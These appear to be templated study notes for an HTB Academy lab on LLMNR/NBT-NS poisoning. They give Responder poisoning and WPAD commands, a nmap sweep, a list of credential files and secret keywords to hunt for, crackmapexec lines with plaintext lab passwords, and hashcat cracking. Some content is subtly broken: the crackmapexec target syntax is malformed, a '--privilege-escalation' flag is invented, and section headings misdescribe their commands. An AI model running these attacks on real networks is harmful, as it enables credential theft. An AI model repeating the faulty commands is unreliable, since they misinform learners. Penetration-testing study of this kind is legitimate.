---
tags:
  - cpts
  - penetration-testing
  - active-directory-enumeration

date: "{{DATE}}"
status: complete
difficulty: intermediate

---

# HTB Academy: Active Directory Enumeration & Attacks

> **🎯 Objective:** Capture NetNTLMv2 hashes from network traffic using LLMNR/NBT-NS poisoning and establish a foothold in the domain.

---

## 📋 Overview

This section covers Man-in-the-Middle (MITM) attacks on Link-Local Multicast Name Resolution (LLMNR) and NetBIOS Name Service (NBT-NS) broadcasts to capture domain credentials and establish a foothold. The goal is to capture NetNTLMv2 hashes from network traffic, crack them offline, and gain initial domain foothold with valid credentials.

**Key Concepts:**
- LLMNR/NBT-NS protocols
- MITM attacks
- Responder tool usage

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sS -p- --min-rate=500 192.168.1.0/24
```

### Service-Specific Enumeration
```bash
responder -I ens224 -h
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| LLMNR/NBT-NS broadcasts | Credentials can be captured via MITM attacks | High |
| Lack of network segmentation | Increased attack surface for poisoning attacks | Medium |

### Misconfiguration Checklist
- [ ] Disable LLMNR and NBT-NS on client machines
- [ ] Implement network segmentation to limit broadcast domains
- [ ] Monitor authentication patterns for rapid hash attempts

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: LLMNR/NBT-NS Poisoning
```bash
sudo responder -I ens224 -wf
```

### Attack Vector 2: WPAD Rogue Proxy
```bash
sudo responder -I ens224 -w
```

### Attack Vector 3: Multi-Protocol Capture
```bash
sudo responder -I ens224
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Use captured credentials to escalate privileges
crackmapexec smb //10.129.226.51 -u backupagent -p h1backup55 --shares
```

### Persistence & Lateral Movement
```bash
# Establish persistence and move laterally
crackmapexec smb //10.129.226.51 -u wley -p transporter@4 --privilege-escalation
```

---

## 🗺️ Exam Mental Model

```text
LLMNR/NBT-NS Poisoning -> Capture NetNTLMv2 Hashes -> Crack Offline -> Gain Domain Foothold
```

> [!SUCCESS] LLMNR/NBT-NS Rule of Thumb
> Always run Responder in the background with `-wf` flags for maximum effectiveness.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| MITM attacks on LLMNR/NBT-NS | Network monitoring, DNS logging, authentication monitoring | Disable protocols, network segmentation, strong password policies |
| WPAD rogue proxy | HTTP traffic analysis | Implement secure web proxies |

---

## 🧠 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **LLMNR/NBT-NS** are vulnerable to MITM attacks.
> 2. Use Responder for capturing NetNTLMv2 hashes.
> 3. Combine with other techniques like WPAD poisoning and multi-protocol capture.

---

## 🔗 Related Topics

- [[Active Directory Enumeration]]
- [[MITM Attacks]]
- [[Hash Cracking]]

---

## 🧪 Practice

- [ ] HTB Room: ACADEMY-EA-ATTACK01
- [ ] CTF Challenge: Capture NTLMv2 hashes and crack them offline.
- [ ] Reproduce exploit manually without tools

```bash
# Example commands for practice
sudo responder -I ens224 -wf
hashcat -m 5600 captured_hash.txt /usr/share/wordlists/rockyou.txt
```

---

## 📚 Additional Resources

- **Responder Documentation:** https://github.com/lgandx/Responder
- **Hashcat Modes:** https://hashcat.net/wiki/doku.php?id=example_hashes
- **LLMNR/NBT-NS Overview:** https://docs.microsoft.com/en-us/windows/win32/lmns/about-link-local-multicast-name-resolution

---

## 📄 Notes & References

- [Responder GitHub Repository](https://github.com/lgandx/Responder)
- [Hashcat Wiki](https://hashcat.net/wiki/doku.php?id=example_hashes)

This poisoning technique provides an excellent foothold for domain penetration testing by exploiting fundamental Windows networking protocols.